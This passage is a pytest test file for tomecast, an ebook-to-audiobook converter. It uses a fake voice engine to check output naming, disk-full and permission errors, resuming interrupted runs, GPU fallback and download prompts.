import array
import dataclasses
import errno
import fcntl
import hashlib
import http.client
import io
import json
import math
import os
import shutil
import signal
import sys
import tarfile
import tempfile
import threading
import time
import wave
from collections.abc import Callable, Iterator, Mapping, Sequence
from pathlib import Path
from types import TracebackType
from typing import Any, ClassVar, NoReturn

import pytest
from epub_factory import NavPoint, Page, build_epub, without_file
from fake_ocr import LOOP, FakeReader, PageReader, no_real_ocr
from fake_speech import FakeKokoroServer, FakeRecogniserServer, skipping, write_speech
from format_factory import book_in_format
from machine_factory import ON_BATTERY, PLUGGED_IN, pin_machine
from pdf_factory import MARGIN, PAGE_HEIGHT, PAGE_WIDTH, Line, PageBuilder, build_pdf, spans

from tomecast import (
    __version__,
    cli,
    downloads,
    listen_back,
    machine,
    manifest,
    ocr,
    packaging,
    voices,
    workdirs,
)
from tomecast import speed as speed_module
from tomecast.audio import wav_info
from tomecast.convert import ConversionProgress
from tomecast.downloads import (
    LOST_CARD_REASON,
    UPDATE_FAILED_NOTE,
    Asset,
    build_in_use,
    failure,
    roll_back,
)
from tomecast.engines import audiocpp, llamacpp
from tomecast.engines.audiocpp import EngineError
from tomecast.engines.llamacpp import LlamaServerError
from tomecast.hardware import GpuDevice
from tomecast.speed import Speeds
from tomecast.spoken_check import WordsSkippedError
from tomecast.workdirs import work_folder


class FakeKokoro:
    """Stands in for KokoroServer: same constructor and context manager, no real engine."""

    fail_with: str | None = None
    fail_after: int | None = None  # chunks to voice before failing, like an interrupted run
    voiced = 0
    made: ClassVar[list["FakeKokoro"]] = []
    gpu_description = "NVIDIA RTX PRO 1000 Blackwell Generation Laptop GPU"
    gpu_warning: str | None = None  # set: a use_gpu run falls back to the CPU
    # set: a use_gpu run starts on the card, and it runs out of memory on this voicing (1 is
    # the first), which then carries on on the CPU, as AutoKokoro does
    oom_at: int | None = None
    lost_at: int | None = None  # likewise, but the card is lost (reset by its driver)
    on_card: ClassVar[list[str]] = []  # what was voiced on the graphics card
    texts: ClassVar[list[str]] = []  # everything the voice was asked to say, across all instances
    on_exit: ClassVar[Callable[[], None] | None] = None  # runs when the engine stops

    def __init__(
        self, root: Path, *, voice: str, speed: float, use_gpu: bool = False, **kwargs: object
    ) -> None:
        self.kwargs = kwargs  # builds=..., as prepare() chose them
        self.speed = speed
        self.label = f"Fake ({voice})"
        self.max_chars = 200
        self.sample_rate = 24000
        self.use_gpu = use_gpu
        self.backend = "vulkan" if use_gpu else "cpu"
        self.warning: str | None = None
        self.fell_back = False
        self.out_of_memory = False
        self.device_lost = False
        self.gpu_description = ""
        self.calls = 0
        FakeKokoro.made.append(self)

    @property
    def voice_speed(self) -> float:  # as KokoroServer: the voice speaks at most 1.5x...
        return audiocpp.split_speed(self.speed)[0]

    @property
    def tempo(self) -> float:  # ...and the rest is a time-stretch, left to whoever plays it
        return audiocpp.split_speed(self.speed)[1]

    def proves(self, builds: Mapping[str, Path]) -> dict[str, Path]:
        # As AutoKokoro: after falling back from the card, all but the engine build.
        engine_slot = audiocpp.AUDIOCPP_VULKAN.slot
        return {s: f for s, f in builds.items() if not (self.fell_back and s == engine_slot)}

    def __enter__(self) -> "FakeKokoro":
        if self.use_gpu and FakeKokoro.gpu_warning:
            self.warning = FakeKokoro.gpu_warning
            self.fell_back = True
            self.backend = "cpu"
        elif self.use_gpu:
            self.gpu_description = FakeKokoro.gpu_description
        return self

    def __exit__(
        self,
        exc_type: type[BaseException] | None,
        exc: BaseException | None,
        tb: TracebackType | None,
    ) -> None:
        if FakeKokoro.on_exit is not None:
            FakeKokoro.on_exit()

    def synthesize(self, text: str, output: Path) -> None:
        self.calls += 1
        if self.use_gpu and not self.fell_back and FakeKokoro.oom_at == self.calls:
            self.warning = audiocpp.RAN_OUT_OF_MEMORY_NOTE  # and it carries on on the CPU
            self.fell_back = self.out_of_memory = True
            self.gpu_description, self.backend = "", "cpu"
        if self.use_gpu and not self.fell_back and FakeKokoro.lost_at == self.calls:
            self.warning = audiocpp.DEVICE_LOST_NOTE  # and it carries on on the CPU
            self.fell_back = self.device_lost = True
            self.gpu_description, self.backend = "", "cpu"
        if self.fail_with:
            raise EngineError(self.fail_with)
        if FakeKokoro.fail_after is not None and FakeKokoro.voiced >= FakeKokoro.fail_after:
            raise EngineError("the voice engine failed (HTTP 500): interrupted")
        FakeKokoro.voiced += 1
        FakeKokoro.texts.append(text)
        if self.use_gpu and not self.fell_back:
            FakeKokoro.on_card.append(text)
        frames = round(len(text) / 15 * 24000 / self.voice_speed)
        samples = array.array("h", (round(8000 * math.sin(i / 8)) for i in range(frames)))
        with wave.open(str(output), "wb") as wav:
            wav.setnchannels(1)
            wav.setsampwidth(2)
            wav.setframerate(24000)
            wav.writeframes(samples.tobytes())


@pytest.fixture(autouse=True)
def no_real_engine(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setattr(cli, "AutoKokoro", FakeKokoro)
    monkeypatch.setattr(cli, "check_system", lambda: None)
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: ())
    monkeypatch.setattr(cli, "engine_speed", lambda root, engine, measuring=None: None)
    monkeypatch.setattr(cli, "known_cpu_speed", lambda root, engine: None)
    monkeypatch.setattr(cli, "known_card_speed", lambda root, engine: None)
    monkeypatch.setattr(cli, "vulkan_possible", lambda: False)
    monkeypatch.setattr(cli, "data_dir", lambda: tmp_path / "data")
    FakeKokoro.fail_with = None
    FakeKokoro.fail_after = None
    FakeKokoro.voiced = 0
    FakeKokoro.made = []
    FakeKokoro.gpu_warning = None
    FakeKokoro.oom_at = None
    FakeKokoro.lost_at = None
    FakeKokoro.on_card = []
    FakeKokoro.texts = []
    FakeKokoro.on_exit = None


def _epub(tmp_path: Path) -> Path:
    return build_epub(
        tmp_path / "story.epub",
        [
            Page("one.xhtml", "<h1>Chapter One</h1><p>It began. It went on.</p>"),
            Page("two.xhtml", "<h1>Chapter Two</h1><p>It ended without a period</p>"),
        ],
        toc=[NavPoint("Chapter One", "one.xhtml"), NavPoint("Chapter Two", "two.xhtml")],
        title="A Story",
    )


def test_version_flag_prints_version(capsys: pytest.CaptureFixture[str]) -> None:
    with pytest.raises(SystemExit) as exit_info:
        cli.main(["--version"])
    assert exit_info.value.code == 0
    assert capsys.readouterr().out.strip() == f"tomecast {__version__}"


def test_no_arguments_prints_help(capsys: pytest.CaptureFixture[str]) -> None:
    assert cli.main([]) == 0
    assert "usage: tomecast" in capsys.readouterr().out


def test_convert_writes_an_audiobook(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    book = _epub(tmp_path)

    assert cli.main(["convert", str(book), "--voice", "bf_emma"]) == 0

    output = tmp_path / "story.m4b"
    assert output.is_file()
    out = capsys.readouterr().out
    assert "Converting “A Story”: 2 chapters" in out
    assert f"Done: {output}" in out
    assert not any((tmp_path / "data" / "cache").iterdir())  # work files cleaned up


@pytest.mark.parametrize("name", ["book.docx", "book.fb2", "book.txt", "book.html", "book.htm"])
def test_convert_accepts_every_readable_format(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], name: str
) -> None:
    book = book_in_format(tmp_path, name)

    assert cli.main(["convert", str(book)]) == 0

    assert book.with_suffix(".m4b").is_file()
    assert "2 chapters" in capsys.readouterr().out


def test_convert_writes_one_mp3_per_chapter(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _epub(tmp_path)

    assert cli.main(["convert", str(book), "--format", "mp3"]) == 0

    folder = tmp_path / "story"
    assert sorted(p.name for p in folder.iterdir()) == [
        "01 - Chapter One.mp3",
        "02 - Chapter Two.mp3",
    ]
    assert not (tmp_path / "story.m4b").exists()
    assert f"Done: {folder} " in capsys.readouterr().out


def test_convert_mp3_honours_output_and_refuses_an_existing_folder(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _epub(tmp_path)
    taken = tmp_path / "mine"
    taken.mkdir()

    assert cli.main(["convert", str(book), "--format", "mp3", "-o", str(taken)]) == 1

    assert "already exists (use --force" in capsys.readouterr().err
    assert list(taken.iterdir()) == []
    assert cli.main(["convert", str(book), "--format", "mp3", "-o", str(taken), "--force"]) == 0
    assert len(list(taken.glob("*.mp3"))) == 2


def test_convert_refuses_to_overwrite_without_force(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _epub(tmp_path)
    (tmp_path / "story.m4b").write_bytes(b"keep me")

    assert cli.main(["convert", str(book)]) == 1
    assert "already exists" in capsys.readouterr().err
    assert (tmp_path / "story.m4b").read_bytes() == b"keep me"

    assert cli.main(["convert", str(book), "--force"]) == 0
    assert (tmp_path / "story.m4b").read_bytes() != b"keep me"


@pytest.mark.parametrize("force", [[], ["--force"]])
@pytest.mark.parametrize(
    ("options", "taken", "message"),
    [
        (["-o", "{tmp}/Audiobooks/"], None, "the folder {tmp}/Audiobooks/ doesn't exist"),
        (["--format", "mp3", "-o", "{tmp}/mine"], "file", "mine is a file, but --format mp3"),
        (["-o", "{tmp}/story.mp3"], None, "story.mp3 ends in .mp3, but the audiobook is an M4B"),
        (["-o", "{tmp}/story.txt"], None, "story.txt doesn't end in .m4b, but the audiobook is"),
        (["-o", "{tmp}/story"], None, "story doesn't end in .m4b, but the audiobook is an M4B"),
    ],
)
def test_convert_refuses_an_output_that_cant_work_before_voicing_anything(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    force: list[str],
    options: list[str],
    taken: str | None,
    message: str,
) -> None:
    book = _epub(tmp_path)
    options = [option.format(tmp=tmp_path) for option in options]
    output = Path(options[-1])
    if taken == "file":
        output.write_bytes(b"keep me")

    assert cli.main(["convert", str(book), *options, *force]) == 1

    err = capsys.readouterr().err
    assert message.format(tmp=tmp_path) in err
    assert "Run the same command again" not in err
    assert FakeKokoro.voiced == 0  # refused in the first second, not after the whole book
    if taken == "file":
        assert output.read_bytes() == b"keep me"
    else:
        assert not output.exists()


def test_convert_mp3_of_a_book_without_an_extension_doesnt_aim_at_the_book(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _epub(tmp_path).rename(tmp_path / "story")  # the reader sniffs it as an EPUB
    original = book.read_bytes()

    assert cli.main(["convert", str(book), "--format", "mp3", "--force"]) == 1

    assert f"the audiobook would replace the book itself ({book})" in capsys.readouterr().err
    assert FakeKokoro.voiced == 0
    assert book.read_bytes() == original
    assert cli.main(["convert", str(book), "--format", "mp3", "-o", str(tmp_path / "s")]) == 0


@pytest.mark.parametrize("output_format", ["m4b", "mp3"])
@pytest.mark.parametrize("force", [[], ["--force"]])
def test_convert_never_writes_the_audiobook_over_the_book(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], force: list[str], output_format: str
) -> None:
    """-o naming the book itself: with --force, the ebook used to be replaced by the M4B."""
    book = tmp_path / "small.txt"
    book.write_text("Chapter One\n\nIt began. It went on.\n", encoding="utf-8")
    original = book.read_bytes()

    arguments = ["convert", str(book), "--format", output_format, "-o", str(book), *force]
    assert cli.main(arguments) == 1

    err = capsys.readouterr().err
    assert f"the audiobook would replace the book itself ({book}); choose another name" in err
    assert FakeKokoro.voiced == 0
    assert book.read_bytes() == original
    assert sorted(p.name for p in tmp_path.iterdir()) == ["small.txt"]


@pytest.mark.parametrize("name", ["story.m4b", "story.M4B", "story.m4a", "story.mp4"])
def test_an_m4b_may_end_in_any_of_its_usual_extensions(tmp_path: Path, name: str) -> None:
    book = _epub(tmp_path)

    cli._check_output(tmp_path / name, "m4b", book, force=False)  # no error

    assert sorted(p.name for p in tmp_path.iterdir()) == ["story.epub"]  # the probe is gone


@pytest.mark.posix_only
@pytest.mark.skipif(
    sys.platform != "win32" and os.geteuid() == 0, reason="root can write to any folder"
)
@pytest.mark.parametrize(
    ("case", "output_format"),
    [
        ("book's folder", "m4b"),
        ("book's folder", "mp3"),
        ("-o", "m4b"),
        ("-o", "mp3"),
        ("existing folder", "mp3"),  # --force: the new MP3s are moved into it
    ],
)
def test_convert_to_a_folder_it_cant_write_to_stops_before_voicing(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], case: str, output_format: str
) -> None:
    """The output folder is checked by writing to it at the start: it used to be found only
    when ffmpeg failed, after the whole book was voiced, and running it again failed too."""
    locked = tmp_path / "locked"
    locked.mkdir()
    book = _epub(tmp_path)
    if case == "book's folder":  # where the audiobook goes without -o
        book = book.rename(locked / book.name)
        arguments = ["convert", str(book)]
    elif case == "-o":
        mine = locked / ("mine.m4b" if output_format == "m4b" else "mine")
        arguments = ["convert", str(book), "-o", str(mine)]
    else:
        arguments = ["convert", str(book), "-o", str(locked), "--force"]
    locked.chmod(0o555)
    try:
        assert cli.main([*arguments, "--format", output_format]) == 1
        assert os.listdir(locked) == ([book.name] if case == "book's folder" else [])
    finally:
        locked.chmod(0o755)

    err = capsys.readouterr().err
    assert f"can't save the audiobook in {locked}: use -o to save it somewhere else" in err
    assert "Run the same command again" not in err
    assert FakeKokoro.voiced == 0
    assert not list(tmp_path.rglob("*.wav"))  # not one piece was voiced


@pytest.mark.parametrize("output_format", ["m4b", "mp3"])
@pytest.mark.parametrize(
    ("code", "message"),
    [
        (errno.EINVAL, "the name “{name}” isn't allowed on the disk holding {tmp}: choose another"),
        (errno.ENAMETOOLONG, "the name “{name}” is too long for the disk holding {tmp}: choose a"),
        (errno.ENOSPC, "the disk holding {tmp} is full: free some space on it, or use -o to save"),
        (errno.EROFS, "can't save the audiobook in {tmp}: use -o to save it somewhere else"),
        (errno.EIO, "can't save the audiobook in {tmp} (Input/output error): use -o to save it"),
    ],
    ids=["EINVAL", "ENAMETOOLONG", "ENOSPC", "EROFS", "EIO"],
)
def test_convert_says_plainly_why_the_output_cant_be_saved(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
    output_format: str,
    code: int,
    message: str,
) -> None:
    """A name a FAT32 stick refuses (":"), a full disk, a read-only disk: said in a sentence
    at the start, not as ffmpeg's log after the whole book is voiced."""
    book = _epub(tmp_path)
    output = tmp_path / ("Dune: Messiah.m4b" if output_format == "m4b" else "Dune: Messiah")
    making = "mkdir" if output_format == "mp3" else "open"
    real = getattr(os, making)

    def refuse(path: str | Path, *args: Any, **kwargs: Any) -> Any:
        if ".partial" in os.fspath(path):
            raise OSError(code, os.strerror(code), os.fspath(path))
        return real(path, *args, **kwargs)

    monkeypatch.setattr(os, making, refuse)
    arguments = ["convert", str(book), "--format", output_format, "-o", str(output)]

    assert cli.main(arguments) == 1

    err = capsys.readouterr().err
    assert message.format(name=output.name, tmp=tmp_path) in err
    assert "ffmpeg" not in err
    assert FakeKokoro.voiced == 0
    assert sorted(p.name for p in tmp_path.iterdir()) == ["story.epub"]


@pytest.mark.parametrize("output_format", ["m4b", "mp3"])
def test_a_disk_with_no_room_left_is_found_before_voicing(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
    output_format: str,
) -> None:
    """An empty file can often still be made on a full disk, so the probe writes a byte; it
    is removed again whatever happens."""
    book = _epub(tmp_path)

    def full(handle: int, data: bytes) -> int:  # the probe's byte is the first thing written
        raise OSError(errno.ENOSPC, os.strerror(errno.ENOSPC))

    monkeypatch.setattr(os, "write", full)

    assert cli.main(["convert", str(book), "--format", output_format]) == 1

    assert f"the disk holding {tmp_path} is full" in capsys.readouterr().err
    assert FakeKokoro.voiced == 0
    assert sorted(p.name for p in tmp_path.iterdir()) == ["story.epub"]


@pytest.mark.posix_only
@pytest.mark.parametrize("output_format", ["m4b", "mp3"])
@pytest.mark.parametrize(
    "length",
    [
        245,  # the name fits, but the hidden name packaging writes first doesn't
        300,  # the name itself doesn't fit: even asking whether it exists fails
    ],
)
def test_an_output_name_too_long_for_the_disk_is_said_plainly(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], output_format: str, length: int
) -> None:
    """Real names, so the disk itself refuses them. A name over the disk's limit (255 bytes
    on ext4) used to crash with a Python traceback when the output was first looked at."""
    if os.pathconf(tmp_path, "PC_NAME_MAX") > 255:
        pytest.skip("this disk allows longer names")
    book = _epub(tmp_path)
    output = tmp_path / ("a" * length + (".m4b" if output_format == "m4b" else ""))

    assert cli.main(["convert", str(book), "--format", output_format, "-o", str(output)]) == 1

    err = capsys.readouterr().err
    assert (
        f"the name “{output.name}” is too long for the disk holding {tmp_path}: choose a "
        "shorter one with -o"
    ) in err
    assert FakeKokoro.voiced == 0
    assert sorted(p.name for p in tmp_path.iterdir()) == ["story.epub"]


@pytest.mark.posix_only
@pytest.mark.skipif(
    sys.platform != "win32" and os.geteuid() == 0, reason="root can look in any folder"
)
@pytest.mark.parametrize(
    ("name", "output_format"),
    [
        ("mine.m4b", "m4b"),
        ("Audiobooks" + os.sep, "m4b"),  # a folder: asking whether it is one fails too
        ("mine", "mp3"),
    ],
)
def test_an_output_in_a_folder_it_cant_look_in_is_said_plainly(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], name: str, output_format: str
) -> None:
    """Like `-o /root/mine.m4b` for anyone else: asking whether the name was taken used to
    crash with a Python traceback."""
    shut = tmp_path / "shut"
    shut.mkdir()
    book = _epub(tmp_path)
    output = os.path.join(shut, name)
    shut.chmod(0o000)
    try:
        arguments = ["convert", str(book), "--format", output_format, "-o", output]
        assert cli.main(arguments) == 1
    finally:
        shut.chmod(0o755)

    err = capsys.readouterr().err
    assert f"can't save the audiobook in {shut}: use -o to save it somewhere else" in err
    assert FakeKokoro.voiced == 0
    assert not list(shut.iterdir())
    assert not list(tmp_path.rglob("*.wav"))  # not one piece was voiced


@pytest.mark.parametrize("output_format", ["m4b", "mp3"])
def test_convert_never_replaces_an_output_that_appears_while_voicing(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
    output_format: str,
) -> None:
    """Two runs with different voices aim at the same story.m4b: the one that finishes
    second doesn't replace the first one's book, though both passed the check at the start."""
    book = _epub(tmp_path)
    target = tmp_path / ("story" if output_format == "mp3" else "story.m4b")
    real = FakeKokoro.synthesize

    def another_run_finishes_first(self: FakeKokoro, text: str, output: Path) -> None:
        if output_format == "mp3":
            target.mkdir(exist_ok=True)
            (target / "01 - Chapter One.mp3").write_bytes(b"another run's book")
        else:
            target.write_bytes(b"another run's book")
        real(self, text, output)

    monkeypatch.setattr(FakeKokoro, "synthesize", another_run_finishes_first)
    arguments = ["convert", str(book), "--format", output_format]

    assert cli.main(arguments) == 1

    err = capsys.readouterr().err
    assert "appeared while this book was being made, so it wasn't replaced" in err
    theirs = target / "01 - Chapter One.mp3" if output_format == "mp3" else target
    assert theirs.read_bytes() == b"another run's book"
    assert sorted(p.name for p in tmp_path.iterdir()) == sorted(["data", "story.epub", target.name])

    # Its audio is kept, so another name carries on from there without voicing again.
    monkeypatch.setattr(FakeKokoro, "synthesize", real)
    voiced = FakeKokoro.voiced
    mine = tmp_path / ("mine" if output_format == "mp3" else "mine.m4b")
    assert cli.main([*arguments, "-o", str(mine)]) == 0
    assert "Picked up where the last run stopped (5 pieces)" in capsys.readouterr().out
    assert FakeKokoro.voiced == voiced
    assert mine.exists()
    assert theirs.read_bytes() == b"another run's book"


def test_convert_with_force_replaces_an_output_that_appears_while_voicing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    book = _epub(tmp_path)
    target = tmp_path / "story.m4b"
    real = FakeKokoro.synthesize

    def another_run_finishes_first(self: FakeKokoro, text: str, output: Path) -> None:
        target.write_bytes(b"another run's book")
        real(self, text, output)

    monkeypatch.setattr(FakeKokoro, "synthesize", another_run_finishes_first)

    assert cli.main(["convert", str(book), "--force"]) == 0
    assert target.read_bytes() != b"another run's book"


@pytest.mark.parametrize(
    ("name", "content", "message"),
    [
        ("missing.epub", None, "doesn't exist"),
        ("book.pdf", b"%PDF-1.7", "book.pdf isn't a PDF, or it's damaged"),
        ("notes.xyz", b"hello", "reads EPUB, PDF, DOCX, FB2, HTML and TXT books"),
        ("picture.txt", bytes(range(256)) * 20, "isn't a text file"),
        ("broken.epub", b"not a zip", "not"),
    ],
)
def test_convert_explains_bad_input(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    name: str,
    content: bytes | None,
    message: str,
) -> None:
    path = tmp_path / name
    if content is not None:
        path.write_bytes(content)
    assert cli.main(["convert", str(path)]) == 1
    assert message in capsys.readouterr().err


def test_downloads_need_permission_when_not_interactive(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    asset = Asset(
        "Kokoro voice model", "https://example.invalid/m.gguf", "0" * 64, 190_000_000, "m"
    )
    monkeypatch.setattr(audiocpp, "required_assets", lambda use_gpu: (asset,))
    monkeypatch.setattr("sys.stdin.isatty", lambda: False)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    captured = capsys.readouterr()
    assert "Kokoro voice model (190 MB)" in captured.out
    assert "--yes" in captured.err


def test_engine_failures_are_reported_without_a_traceback(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    FakeKokoro.fail_with = "the voice engine failed (HTTP 500): out of memory"

    assert cli.main(["convert", str(_epub(tmp_path))]) == 1

    err = capsys.readouterr().err
    assert "out of memory" in err
    assert "saved" not in err  # nothing was voiced, so there's nothing to resume
    assert not (tmp_path / "story.m4b").exists()


def test_voices_lists_every_language(capsys: pytest.CaptureFixture[str]) -> None:
    assert cli.main(["voices"]) == 0
    out = capsys.readouterr().out
    assert "American English: af_alloy" in out
    assert "bm_george" in out
    assert "Mandarin Chinese: zf_xiaobei" in out
    assert "Default: af_heart" in out


@pytest.mark.parametrize("command", ["convert", "preview"])
def test_japanese_voices_are_not_offered(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], command: str
) -> None:
    """The voice model Tomecast downloads can't speak Japanese: every chunk failed."""
    assert cli.main(["voices"]) == 0
    out = capsys.readouterr().out
    assert "Japanese" not in out
    assert "jf_" not in out and "jm_" not in out
    target = str(_epub(tmp_path)) if command == "convert" else "Hello."
    with pytest.raises(SystemExit) as exit_info:
        cli.main([command, target, "--voice", "jf_alpha"])
    assert exit_info.value.code == 2
    assert "invalid choice: 'jf_alpha'" in capsys.readouterr().err


@pytest.mark.parametrize("speed", ["3.5", "0.1", "fast"])
def test_a_bad_speed_is_rejected_before_anything_happens(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], speed: str
) -> None:
    with pytest.raises(SystemExit) as exit_info:
        cli.main(["convert", str(_epub(tmp_path)), "--speed", speed])
    assert exit_info.value.code == 2
    assert "--speed" in capsys.readouterr().err


def test_a_failed_run_keeps_its_work_and_the_next_run_resumes(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _epub(tmp_path)
    FakeKokoro.fail_after = 2

    assert cli.main(["convert", str(book)]) == 1
    assert "Run the same command again to continue" in capsys.readouterr().err

    FakeKokoro.fail_after = None
    assert cli.main(["convert", str(book)]) == 0
    out = capsys.readouterr().out
    assert "Picked up where the last run stopped (2 pieces)" in out
    assert not list((tmp_path / "data" / "cache").glob("convert-*"))  # cleaned up on success


def test_saved_audio_that_cant_be_reused_is_named_and_the_whole_book_is_voiced(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """0.2.0 promised "Run the same command again to continue", but an update to the engine
    changes the work folder's key: the next run starts from the first piece. It says so,
    instead of starting again without a word, and still voices every sentence."""
    book = _epub(tmp_path)
    FakeKokoro.fail_after = 2
    assert cli.main(["convert", str(book)]) == 1
    assert "Run the same command again to continue" in capsys.readouterr().err
    [old] = (tmp_path / "data" / "cache").glob("convert-*")
    first_run = list(FakeKokoro.texts)
    assert len(first_run) == 2

    monkeypatch.setattr(workdirs, "AUDIOCPP_VERSION", "9.9.9")  # an upgrade's new build
    FakeKokoro.fail_after = None
    FakeKokoro.texts = []
    assert cli.main(["convert", str(book), "--no-gpu"]) == 0

    captured = capsys.readouterr()
    assert (
        "Note: This book was partly voiced before (2 pieces), but that audio was made with a "
        "different build of the voice engine or its models and can't be reused, so the book "
        "starts again from the first piece." in captured.err
    )
    assert "Picked up where the last run stopped" not in captured.out
    assert FakeKokoro.texts[:2] == first_run  # from the first piece again
    spoken = " ".join(FakeKokoro.texts)
    for sentence in ("It began.", "It went on.", "It ended without a period"):
        assert sentence in spoken  # the whole book, every sentence
    assert len(list(tmp_path.glob("*.m4b"))) == 1
    assert old.is_dir()  # the old audio isn't mixed in, nor thrown away


def test_the_note_about_saved_audio_that_cant_be_reused_is_said_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Printed, it has been seen: a run that resumes the new folder doesn't say it again."""
    book = _epub(tmp_path)
    FakeKokoro.fail_after = 2
    assert cli.main(["convert", str(book), "--no-gpu"]) == 1
    monkeypatch.setattr(workdirs, "AUDIOCPP_VERSION", "9.9.9")  # an upgrade's new build
    FakeKokoro.fail_after = 3  # counts every run's pieces: one more
    assert cli.main(["convert", str(book), "--no-gpu"]) == 1
    assert "partly voiced before (2 pieces)" in capsys.readouterr().err

    FakeKokoro.fail_after = None
    assert cli.main(["convert", str(book), "--no-gpu"]) == 0

    captured = capsys.readouterr()
    assert "partly voiced before" not in captured.err
    assert "Picked up where the last run stopped (1 piece" in captured.out


def test_doctor_names_a_damaged_premium_voice_model(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A file of the pinned size isn't hashed to see whether it needs downloading, but the
    doctor hashes it: the premium voice's row says it's damaged, as the Installed list does,
    not "installed"."""
    root = tmp_path / "data"
    model = dataclasses.replace(
        manifest.MING_Q8, sha256=hashlib.sha256(b"0123456789").hexdigest(), size=10
    )
    monkeypatch.setattr(voices, "required_assets", lambda voice, use_gpu: (model,))
    (root / model.path).parent.mkdir(parents=True)
    (root / model.path).write_bytes(b"0123456780")  # the same size, one byte changed

    assert cli._premium_state(root, None) == (
        f"damaged ({model.name}: the size or checksum is wrong), will be downloaded again when "
        "it's next needed; the graphics cards weren't checked"
    )
    (root / model.path).write_bytes(b"0123456789")
    assert cli._premium_state(root, None).startswith("installed;")


def test_doctor_keeps_an_add_ons_licence_and_parts_its_sizes_when_a_file_is_damaged(
    tmp_path: Path,
) -> None:
    """Only the damaged file is downloaded *again*; the ones never downloaded are counted
    apart, and the licence is still named."""
    root = tmp_path / "data"
    layout, ocr_model, vision = manifest.OCR_ADDON.assets
    (root / layout.path).parent.mkdir(parents=True, exist_ok=True)
    (root / layout.path).write_bytes(b"not the model")

    state = cli._addon_state(manifest.OCR_ADDON, root)

    again = cli._megabytes(layout.size)
    new = cli._megabytes(ocr_model.size + vision.size)
    total = cli._megabytes(layout.size + ocr_model.size + vision.size)
    assert state.startswith(
        f"damaged ({layout.name}: the size or checksum is wrong), so {again} will be downloaded "
        f"again and {new} downloaded when it's next used, after asking ({total} in all, "
        f"{manifest.OCR_ADDON.licence})"
    )


def test_the_same_book_cant_be_converted_twice_at_once(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _epub(tmp_path)
    workdir = work_folder(tmp_path / "data", book, "af_heart", 1.0)
    with (workdir / ".lock").open("w") as handle:
        fcntl.flock(handle, fcntl.LOCK_EX)  # another run is busy with this book

        assert cli.main(["convert", str(book)]) == 1

    assert "already being converted" in capsys.readouterr().err


def test_gui_passes_the_book_to_the_window(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    seen: list[list[str]] = []

    def fake_run(argv: Sequence[str] | None = None) -> int:
        seen.append(list(argv or []))
        return 0

    monkeypatch.setattr("tomecast.gui.run", fake_run)
    assert cli.main(["gui"]) == 0
    assert cli.main(["gui", str(tmp_path / "book.epub")]) == 0
    assert seen == [[], [str(tmp_path / "book.epub")]]


def test_gui_that_cannot_start_reports_an_error(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def broken(argv: Sequence[str] | None = None) -> int:
        raise ImportError("libGL.so.1: cannot open shared object file")

    monkeypatch.setattr("tomecast.gui.run", broken)
    assert cli.main(["gui"]) == 1
    err = capsys.readouterr().err
    assert err.startswith("tomecast: error: the desktop window can't start")
    assert "libGL" in err


def test_desktop_entry_install_and_uninstall(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path))
    monkeypatch.setenv("PATH", str(tmp_path / "none"))
    assert cli.main(["desktop-entry", "install"]) == 0
    assert (tmp_path / "applications" / "tomecast.desktop").is_file()
    assert "app launcher" in capsys.readouterr().out
    assert cli.main(["desktop-entry", "uninstall"]) == 0
    assert not (tmp_path / "applications" / "tomecast.desktop").exists()


def test_desktop_entry_needs_an_action() -> None:
    with pytest.raises(SystemExit):
        cli.main(["desktop-entry"])


def test_the_cpu_is_used_when_there_is_no_vulkan(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    assert [engine.use_gpu for engine in FakeKokoro.made] == [False]
    assert "Using the CPU (no graphics card found)." in capsys.readouterr().out


def test_the_graphics_card_is_the_default_when_vulkan_is_possible(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    assert [engine.use_gpu for engine in FakeKokoro.made] == [True]
    out = capsys.readouterr().out
    assert "Using the graphics card: NVIDIA RTX PRO 1000 Blackwell Generation Laptop GPU." in out


def test_no_gpu_turns_the_graphics_card_off(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
